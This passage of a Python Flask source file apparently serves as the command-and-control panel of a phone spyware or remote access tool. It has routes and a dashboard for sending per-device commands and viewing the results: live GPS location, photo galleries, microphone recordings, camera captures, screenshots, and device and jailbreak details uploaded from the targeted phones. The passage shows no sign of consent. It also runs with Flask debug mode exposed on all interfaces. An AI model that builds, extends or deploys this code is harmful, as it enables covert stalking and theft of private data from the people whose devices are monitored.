                                        html += '<audio controls style="width: 100%; margin: 10px 0;"><source src="' + rec.path + '" type="audio/mpeg">Your browser does not support audio.</audio>';
                                        html += '</div>';
                                    }
                                    html += '</div>';
                                }
                                html += '</div>';
                                document.getElementById('micContent').innerHTML = html;
                            }
                        }
                    });
            }
            
            function closeMicWindow() {
                document.getElementById('micWindow').style.display = 'none';
                clearInterval(micInterval);
                currentMicSerial = null;
                currentMicSeconds = null;
            }
            
            function centerMicWindow() {
                const win = document.getElementById('micWindow');
                const width = Math.min(window.innerWidth * 0.8, 800);
                const height = window.innerHeight * 0.7;
                win.style.width = width + 'px';
                win.style.height = height + 'px';
                win.style.left = (window.innerWidth - width) / 2 + 'px';
                win.style.top = (window.innerHeight - height) / 2 + 'px';
            }
            
            const micHeader = document.getElementById('micHeader');
            const micWindow = document.getElementById('micWindow');
            let isDraggingMic = false;
            let micInitialX, micInitialY;
            
            micHeader.addEventListener('mousedown', (e) => {
                isDraggingMic = true;
                micInitialX = e.clientX - micWindow.offsetLeft;
                micInitialY = e.clientY - micWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDraggingMic) {
                    e.preventDefault();
                    micWindow.style.left = (e.clientX - micInitialX) + 'px';
                    micWindow.style.top = (e.clientY - micInitialY) + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDraggingMic = false;
            });
            
            let locationInterval = null;
            let currentLocationSerial = null;
            let lastLocationData = null;
            
            function showLocationWindow(serial) {
                currentLocationSerial = serial;
                lastLocationData = null;
                document.getElementById('locationWindow').style.display = 'block';
                centerLocationWindow();
                
                document.getElementById('locationContent').innerHTML = 
                    '<div class="screenshot-loading">Requesting location...</div>';
                
                sendLocationCommand();
                updateLocation();
                locationInterval = setInterval(updateLocation, 2000);
            }
            
            function sendLocationCommand() {
                fetch('/control-panel/api', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentLocationSerial, action: 'location' })
                });
            }
            
            function updateLocation() {
                fetch('/control-panel/latest-location/' + currentLocationSerial)
                    .then(response => response.json())
                    .then(data => {
                        if (data.location) {
                            const locationStr = JSON.stringify(data.location);
                            if (locationStr !== lastLocationData) {
                                lastLocationData = locationStr;
                                
                                let html = '<div style="color: #00ff88; text-align: left; padding: 20px;">';
                                html += '<div style="font-size: 1.5em; margin-bottom: 30px; padding: 25px; background: rgba(0, 255, 136, 0.1); border-radius: 8px; border: 2px solid #00ff88;">';
                                html += '<div style="font-weight: bold; margin-bottom: 20px; color: #00ff88; text-align: center;">📍 Location Data</div>';
                                
                                html += '<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 15px; margin-top: 15px;">';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Latitude</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + data.location.latitude + '°</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Longitude</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + data.location.longitude + '°</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Altitude</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + data.location.altitude.toFixed(2) + ' m</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Accuracy</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + data.location.accuracy + ' m</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Speed</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + (data.location.speed >= 0 ? data.location.speed.toFixed(2) + ' m/s' : 'N/A') + '</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Course</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + (data.location.course >= 0 ? data.location.course.toFixed(2) + '°' : 'N/A') + '</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Altitude Accuracy</div>';
                                html += '<div style="font-size: 1.3em; font-weight: bold;">' + data.location.altitude_accuracy.toFixed(2) + ' m</div>';
                                html += '</div>';
                                
                                html += '<div style="padding: 15px; background: rgba(0, 255, 136, 0.05); border-radius: 5px; grid-column: 1 / -1;">';
                                html += '<div style="color: #00cc6a; font-size: 0.9em; margin-bottom: 5px;">Timestamp</div>';
                                html += '<div style="font-size: 1.1em; font-weight: bold;">' + data.location.timestamp + '</div>';
                                html += '</div>';
                                
                                html += '</div>';
                                html += '</div>';
                                
                                html += '<div style="margin-top: 20px; text-align: center;">';
                                html += '<a href="https://www.google.com/maps?q=' + data.location.latitude + ',' + data.location.longitude + '" target="_blank" style="display: inline-block; padding: 12px 30px; background: linear-gradient(90deg, #00ff88, #00cc6a); color: #0d2818; text-decoration: none; border-radius: 5px; font-weight: bold; transition: all 0.2s ease;">Open in Google Maps 🗺️</a>';
                                html += '</div>';
                                
                                html += '</div>';
                                document.getElementById('locationContent').innerHTML = html;
                            }
                        }
                    });
            }
            
            function closeLocationWindow() {
                document.getElementById('locationWindow').style.display = 'none';
                clearInterval(locationInterval);
                lastLocationData = null;
                
                fetch('/control-panel/stop-command', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentLocationSerial, action: 'location' })
                });
                
                currentLocationSerial = null;
            }
            
            function centerLocationWindow() {
                const win = document.getElementById('locationWindow');
                const width = Math.min(window.innerWidth * 0.6, 700);
                const height = window.innerHeight * 0.7;
                win.style.width = width + 'px';
                win.style.height = height + 'px';
                win.style.left = (window.innerWidth - width) / 2 + 'px';
                win.style.top = (window.innerHeight - height) / 2 + 'px';
            }
            
            const locationHeader = document.getElementById('locationHeader');
            const locationWindow = document.getElementById('locationWindow');
            let isDraggingLocation = false;
            let locationInitialX, locationInitialY;
            
            locationHeader.addEventListener('mousedown', (e) => {
                isDraggingLocation = true;
                locationInitialX = e.clientX - locationWindow.offsetLeft;
                locationInitialY = e.clientY - locationWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDraggingLocation) {
                    e.preventDefault();
                    locationWindow.style.left = (e.clientX - locationInitialX) + 'px';
                    locationWindow.style.top = (e.clientY - locationInitialY) + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDraggingLocation = false;
            });
            
            let imagesInterval = null;
            let currentImagesSerial = null;
            let lastImagesData = null;
            
            function showImagesWindow(serial) {
                currentImagesSerial = serial;
                lastImagesData = null;
                document.getElementById('imagesWindow').style.display = 'block';
                centerImagesWindow();
                
                document.getElementById('imagesContent').innerHTML = 
                    '<div class="screenshot-loading">Requesting images...</div>';
                
                sendImagesCommand();
                updateImages();
                imagesInterval = setInterval(updateImages, 3000);
            }
            
            function sendImagesCommand() {
                fetch('/control-panel/api', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentImagesSerial, action: 'images' })
                });
            }
            
            function updateImages() {
                fetch('/control-panel/latest-images/' + currentImagesSerial)
                    .then(response => response.json())
                    .then(data => {
                        if (data.images && data.images.length > 0) {
                            const imagesStr = JSON.stringify(data.images);
                            if (imagesStr !== lastImagesData) {
                                lastImagesData = imagesStr;
                                
                                let html = '<div style="color: #00ff88;">';
                                html += '<div style="margin-bottom: 20px; padding: 15px; background: rgba(0, 255, 136, 0.1); border-radius: 8px; border: 2px solid #00ff88;">';
                                html += '<div style="font-weight: bold; color: #00ff88;">📸 Total Images: ' + data.images.length + '</div>';
                                html += '</div>';
                                
                                html += '<div style="display: grid; grid-template-columns: repeat(auto-fill, minmax(200px, 1fr)); gap: 15px;">';
                                
                                data.images.forEach((image, index) => {
                                    html += '<div style="background: rgba(0, 255, 136, 0.05); border-radius: 8px; padding: 10px; border: 1px solid rgba(0, 255, 136, 0.3); transition: all 0.3s ease;" onmouseover="this.style.borderColor=\"#00ff88\"" onmouseout="this.style.borderColor=\"rgba(0, 255, 136, 0.3)\"">';
                                    html += '<a href="' + image.path + '" target="_blank" style="text-decoration: none;">';
                                    html += '<img src="' + image.path + '" style="width: 100%; height: 150px; object-fit: cover; border-radius: 5px; margin-bottom: 8px;" alt="Image ' + (index + 1) + '">';
                                    html += '<div style="font-size: 0.85em; color: #00cc6a; text-align: center; word-break: break-all;">' + image.filename + '</div>';
                                    html += '</a>';
                                    html += '</div>';
                                });
                                
                                html += '</div>';
                                html += '</div>';
                                document.getElementById('imagesContent').innerHTML = html;
                            }
                        } else {
                            if (lastImagesData === null) {
                                document.getElementById('imagesContent').innerHTML = 
                                    '<div class="screenshot-loading">No images found. Waiting for images...</div>';
                            }
                        }
                    });
            }
            
            function closeImagesWindow() {
                document.getElementById('imagesWindow').style.display = 'none';
                clearInterval(imagesInterval);
                lastImagesData = null;
                
                fetch('/control-panel/stop-command', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ serial_number: currentImagesSerial, action: 'images' })
                });
                
                currentImagesSerial = null;
            }
            
            function centerImagesWindow() {
                const win = document.getElementById('imagesWindow');
                const width = Math.min(window.innerWidth * 0.9, 1200);
                const height = window.innerHeight * 0.85;
                win.style.width = width + 'px';
                win.style.height = height + 'px';
                win.style.left = (window.innerWidth - width) / 2 + 'px';
                win.style.top = (window.innerHeight - height) / 2 + 'px';
            }
            
            const imagesHeader = document.getElementById('imagesHeader');
            const imagesWindow = document.getElementById('imagesWindow');
            let isDraggingImages = false;
            let imagesInitialX, imagesInitialY;
            
            imagesHeader.addEventListener('mousedown', (e) => {
                isDraggingImages = true;
                imagesInitialX = e.clientX - imagesWindow.offsetLeft;
                imagesInitialY = e.clientY - imagesWindow.offsetTop;
            });
            
            document.addEventListener('mousemove', (e) => {
                if (isDraggingImages) {
                    e.preventDefault();
                    imagesWindow.style.left = (e.clientX - imagesInitialX) + 'px';
                    imagesWindow.style.top = (e.clientY - imagesInitialY) + 'px';
                }
            });
            
            document.addEventListener('mouseup', () => {
                isDraggingImages = false;
            });
        </script>
    </body>
    </html>
    '''
    
    return render_template_string(html, devices=devices)

@app.route('/control-panel/device-info/<serial_number>')
def get_device_info(serial_number):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute('''
        SELECT device_data, memory_data, storage_data, hardware_data, battery_data, jailbreak_data, network_data
        FROM clients WHERE device_data LIKE ?
    ''', (f'%{serial_number}%',))
    result = cursor.fetchone()
    conn.close()
    
    if result:
        return jsonify({
            'device': json.loads(result[0]),
            'memory': json.loads(result[1]),
            'storage': json.loads(result[2]),
            'hardware': json.loads(result[3]),
            'battery': json.loads(result[4]),
            'jailbreak': json.loads(result[5]),
            'network': json.loads(result[6])
        }), 200
    else:
        return jsonify({'error': 'Device not found'}), 404

@app.route('/control-panel/api', methods=['POST'])
def control_panel_api():
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    data = request.get_json()
    serial_number = data.get('serial_number')
    action = data.get('action')
    
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute('INSERT INTO commands (serial_number, command) VALUES (?, ?)', (serial_number, action))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success', 'serial_number': serial_number, 'action': action}), 201

@app.route('/control-panel/latest-screenshot/<serial_number>')
def get_latest_screenshot(serial_number):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    upload_path = os.path.join(UPLOAD_FOLDER, serial_number, 'screenshot')
    
    if not os.path.exists(upload_path):
        return jsonify({'screenshot': None}), 200
    
    files = [f for f in os.listdir(upload_path) if os.path.isfile(os.path.join(upload_path, f))]
    if not files:
        return jsonify({'screenshot': None}), 200
    
    files.sort(key=lambda x: os.path.getmtime(os.path.join(upload_path, x)), reverse=True)
    latest_file = files[0]
    
    return jsonify({'screenshot': f'/uploads/{serial_number}/screenshot/{latest_file}'}), 200

@app.route('/control-panel/stop-command', methods=['POST'])
def stop_command():
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    data = request.get_json()
    serial_number = data.get('serial_number')
    action = data.get('action')
    
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute('UPDATE commands SET executed = 1, command = "" WHERE serial_number = ? AND command = ? AND executed = 0', (serial_number, action))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success'}), 200

@app.route('/control-panel/latest-camera/<serial_number>/<camera_type>')
def get_latest_camera(serial_number, camera_type):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    upload_path = os.path.join(UPLOAD_FOLDER, serial_number, f'camera_{camera_type}')
    
    if not os.path.exists(upload_path):
        return jsonify({'camera': None}), 200
    
    files = [f for f in os.listdir(upload_path) if os.path.isfile(os.path.join(upload_path, f))]
    if not files:
        return jsonify({'camera': None}), 200
    
    files.sort(key=lambda x: os.path.getmtime(os.path.join(upload_path, x)), reverse=True)
    latest_file = files[0]
    
    return jsonify({'camera': f'/uploads/{serial_number}/camera_{camera_type}/{latest_file}'}), 200

@app.route('/control-panel/latest-images/<serial_number>')
def get_latest_images(serial_number):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    upload_path = os.path.join(UPLOAD_FOLDER, serial_number, 'images')
    
    if not os.path.exists(upload_path):
        return jsonify({'images': []}), 200
    
    files = [f for f in os.listdir(upload_path) if os.path.isfile(os.path.join(upload_path, f))]
    if not files:
        return jsonify({'images': []}), 200
    
    # Sort by modification time, newest first
    files.sort(key=lambda x: os.path.getmtime(os.path.join(upload_path, x)), reverse=True)
    
    images = []
    for file in files:
        images.append({
            'filename': file,
            'path': f'/uploads/{serial_number}/images/{file}'
        })
    
    return jsonify({'images': images}), 200

@app.route('/control-panel/latest-location/<serial_number>')
def get_latest_location(serial_number):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    upload_path = os.path.join(UPLOAD_FOLDER, serial_number, 'location')
    
    if not os.path.exists(upload_path):
        return jsonify({'location': None}), 200
    
    files = [f for f in os.listdir(upload_path) if f.endswith('.json') and os.path.isfile(os.path.join(upload_path, f))]
    if not files:
        return jsonify({'location': None}), 200
    
    files.sort(key=lambda x: os.path.getmtime(os.path.join(upload_path, x)), reverse=True)
    latest_file = files[0]
    
    try:
        with open(os.path.join(upload_path, latest_file), 'r') as f:
            location_data = json.load(f)
        return jsonify({'location': location_data}), 200
    except Exception as e:
        return jsonify({'location': None, 'error': str(e)}), 200

@app.route('/control-panel/latest-mic/<serial_number>')
def get_latest_mic(serial_number):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    
    base_path = os.path.join(UPLOAD_FOLDER, serial_number)
    
    if not os.path.exists(base_path):
        return jsonify({'recordings': []}), 200
    
    # Get all mic-* directories AND mic directory
    all_recordings = []
    for item in os.listdir(base_path):
        item_path = os.path.join(base_path, item)
        if os.path.isdir(item_path) and (item.startswith('mic-') or item == 'mic'):
            files = [f for f in os.listdir(item_path) if os.path.isfile(os.path.join(item_path, f))]
            for file in files:
                file_path = os.path.join(item_path, file)
                all_recordings.append({
                    'filename': file,
                    'path': f'/uploads/{serial_number}/{item}/{file}',
                    'mtime': os.path.getmtime(file_path),
                    'command': item
                })
    
    # Sort by modification time, newest first
    all_recordings.sort(key=lambda x: x['mtime'], reverse=True)
    
    # Return top 10
    return jsonify({'recordings': all_recordings[:10]}), 200

@app.route('/uploads/<path:filepath>')
def serve_upload(filepath):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    return send_from_directory(UPLOAD_FOLDER, filepath)

@app.route('/static/<path:filename>')
def serve_static(filename):
    if request.remote_addr != '127.0.0.1':
        abort(403)
    return send_from_directory(STATIC_FOLDER, filename)

if __name__ == '__main__':
    init_db()
    app.run(debug=True, host='0.0.0.0',port=80)
